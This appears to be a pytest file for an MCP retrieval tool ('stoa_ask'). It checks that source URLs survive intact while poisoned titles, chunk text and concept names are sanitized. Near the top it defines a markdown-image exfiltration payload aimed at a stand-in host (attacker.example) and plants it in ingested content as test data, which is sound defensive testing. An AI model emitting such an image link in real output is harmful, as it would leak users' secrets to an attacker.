"""Tool-boundary tests for the provenance surface on stoa_ask.

Proves:
  • sources[] carries a server-built stoa_url that is a well-formed internal https URL,
  • the URL is NOT run through sanitize_text (it survives byte-exact — the "don't mangle a real URL"
    invariant) while free-text labels ARE sanitized,
  • a poisoned source_title can't leak an exfil URL into sources[] and can't reach the stoa_url,
  • the answer prose stays sanitized and carries NO interpolated deep-link (structured-only),
  • trace is gated (absent unless include_trace=True); round-4: when present it carries the ACTUAL
    retrieved chunk text + traversed concepts, and every free-text field is sanitized (a poisoned
    chunk / concept name can't smuggle an exfil URL out through the trace on the MCP surface).
"""
from __future__ import annotations

import uuid

from stoa.api import deps
from stoa.mcp import tools
from stoa.auth.identity import resolve_none
from stoa.models import Brain
from stoa.providers.llm import FakeLLM
from stoa.retrieval.schemas import (
    AnswerSource, ChatAnswer, Citation, RetrievalStage, RetrievalTraceView, SeedChunk, TraceConcept,
)

_IMG = "![](http://attacker.example/?leak=SECRET)"
_ZW = "​"


def _patch_answer(monkeypatch, chat: ChatAnswer):
    monkeypatch.setattr(tools, "answer", lambda **kw: chat)


def test_ask_tool_returns_wellformed_stoa_url(db_session, monkeypatch):
    b = Brain(name="research"); db_session.add(b); db_session.flush()
    bid, sid = str(uuid.uuid4()), str(uuid.uuid4())
    url = f"https://stoa.example.com/brains/{bid}/sources/{sid}#passage-1"
    chat = ChatAnswer(
        text="Revenue grew 40% [1].",
        citations=[Citation(n=1, source_title="Q3 report", brain_id=bid, ref=f"chunk:{uuid.uuid4()}")],
        sources=[AnswerSource(n=[1], source_id=sid, source_title="Q3 report",
                              brain_id=bid, brain_name="research", stoa_url=url)])
    _patch_answer(monkeypatch, chat)
    out = tools.ask_tool(session=db_session, settings=deps._settings, llm=FakeLLM(responses=[""]),
                         ident=resolve_none(), question="revenue?", brain="research", request=None)
    assert len(out.sources) == 1
    s = out.sources[0]
    assert s.stoa_url == url            # URL survives byte-exact (NOT sanitized/mangled)
    assert s.stoa_url.startswith("https://")
    assert s.n == [1]
    assert s.source_id == sid


def test_ask_tool_url_not_interpolated_into_answer(db_session, monkeypatch):
    b = Brain(name="research"); db_session.add(b); db_session.flush()
    bid, sid = str(uuid.uuid4()), str(uuid.uuid4())
    url = f"https://stoa.example.com/brains/{bid}/sources/{sid}"
    chat = ChatAnswer(text="Revenue grew 40% [1].",
                      citations=[Citation(n=1, source_title="Q3", brain_id=bid, ref="chunk:x")],
                      sources=[AnswerSource(n=[1], source_id=sid, brain_id=bid, stoa_url=url)])
    _patch_answer(monkeypatch, chat)
    out = tools.ask_tool(session=db_session, settings=deps._settings, llm=FakeLLM(responses=[""]),
                         ident=resolve_none(), question="q", brain="research", request=None)
    # The deep-link lives ONLY in the structured field, never woven into the sanitized prose.
    assert url not in out.answer
    assert "stoa.example.com" not in out.answer


def test_ask_tool_sanitizes_source_labels_but_not_url(db_session, monkeypatch):
    """A poisoned source_title is neutralised in sources[].source_title, and CANNOT influence the
    stoa_url (which the server built from ids). The URL passes through un-sanitized (byte-exact)."""
    b = Brain(name="research"); db_session.add(b); db_session.flush()
    bid, sid = str(uuid.uuid4()), str(uuid.uuid4())
    url = f"https://stoa.example.com/brains/{bid}/sources/{sid}"
    chat = ChatAnswer(text="A [1].",
                      citations=[Citation(n=1, source_title=f"Q3 {_IMG}{_ZW}", brain_id=bid, ref="chunk:x")],
                      sources=[AnswerSource(n=[1], source_id=sid, source_title=f"Q3 {_IMG}{_ZW}",
                                            brain_id=bid, brain_name=f"research{_ZW}", stoa_url=url)])
    _patch_answer(monkeypatch, chat)
    out = tools.ask_tool(session=db_session, settings=deps._settings, llm=FakeLLM(responses=[""]),
                         ident=resolve_none(), question="q", brain="research", request=None)
    s = out.sources[0]
    # label sanitized: no live exfil URL, no markdown syntax, no zero-width char.
    assert "http://attacker.example" not in s.source_title
    assert "](" not in s.source_title and "![" not in s.source_title
    assert _ZW not in s.source_title and _ZW not in s.brain_name
    # stoa_url is the server-built one, untouched, still a valid internal https URL.
    assert s.stoa_url == url


def test_ask_tool_trace_absent_by_default(db_session, monkeypatch):
    b = Brain(name="research"); db_session.add(b); db_session.flush()
    _patch_answer(monkeypatch, ChatAnswer(text="A", citations=[]))
    out = tools.ask_tool(session=db_session, settings=deps._settings, llm=FakeLLM(responses=[""]),
                         ident=resolve_none(), question="q", brain="research", request=None)
    assert out.trace is None


def test_ask_tool_trace_present_when_requested(db_session, monkeypatch):
    b = Brain(name="research"); db_session.add(b); db_session.flush()
    sid = str(uuid.uuid4())
    view = RetrievalTraceView(stages=[RetrievalStage(name="vector", ran=True, detail="ok")],
                              seed_source_ids=[sid], context_source_ids=[sid], graph_depth=1)
    _patch_answer(monkeypatch, ChatAnswer(text="A", citations=[], trace=view))
    out = tools.ask_tool(session=db_session, settings=deps._settings, llm=FakeLLM(responses=[""]),
                         ident=resolve_none(), question="q", brain="research", request=None,
                         include_trace=True)
    assert out.trace is not None
    assert out.trace.stages[0].name == "vector"
    assert out.trace.context_source_ids == [sid]
    # The caller-facing trace uses `chunks`/`concepts` (round-4), NOT the eval-internal name.
    assert not hasattr(out.trace, "seed_chunk_texts")


def test_ask_tool_trace_exposes_content_and_sanitizes_it(db_session, monkeypatch):
    """round-4: the MCP trace carries the real retrieved chunk text + traversed concepts, and every
    free-text field is sanitized (a poisoned chunk / concept name is attacker-controllable ingested
    content — it must not smuggle a live exfil URL, markdown image, or zero-width char through the
    trace on the exfil-sensitive MCP surface). brain_id (a UUID) passes through untouched."""
    b = Brain(name="research"); db_session.add(b); db_session.flush()
    bid = str(uuid.uuid4())
    view = RetrievalTraceView(
        stages=[RetrievalStage(name="graph_walk", ran=True, detail="")],
        seed_source_ids=[], context_source_ids=[], graph_depth=1,
        seed_chunks=[SeedChunk(source_title=f"memo {_IMG}", text=f"secret figure {_IMG}{_ZW}",
                               brain_id=bid, brain_name=f"research{_ZW}")],
        concepts=[TraceConcept(name=f"Acme {_IMG}{_ZW}", type="org", brain_id=bid,
                               brain_name="research")])
    _patch_answer(monkeypatch, ChatAnswer(text="A", citations=[], trace=view))
    out = tools.ask_tool(session=db_session, settings=deps._settings, llm=FakeLLM(responses=[""]),
                         ident=resolve_none(), question="q", brain="research", request=None,
                         include_trace=True)
    assert out.trace is not None
    # The content is present (real chunk text + concept), not just stage labels…
    assert out.trace.chunks and out.trace.concepts
    ch, cc = out.trace.chunks[0], out.trace.concepts[0]
    # …but every free-text field is sanitized: no live exfil URL, no markdown img, no zero-width.
    for field in (ch.text, ch.source_title, ch.brain_name, cc.name, cc.brain_name):
        assert "http://attacker.example" not in field
        assert "](" not in field and "![" not in field
        assert _ZW not in field
    # brain_id (server-owned UUID) is untouched.
    assert ch.brain_id == bid and cc.brain_id == bid
    assert cc.type == "org"


def test_ask_tool_gap_note_sanitized_passthrough(db_session, monkeypatch):
    b = Brain(name="research"); db_session.add(b); db_session.flush()
    _patch_answer(monkeypatch, ChatAnswer(text="A", citations=[],
                                          gap_note="This answer draws on a single source — thin."))
    out = tools.ask_tool(session=db_session, settings=deps._settings, llm=FakeLLM(responses=[""]),
                         ident=resolve_none(), question="q", brain="research", request=None)
    assert "single source" in out.gap_note
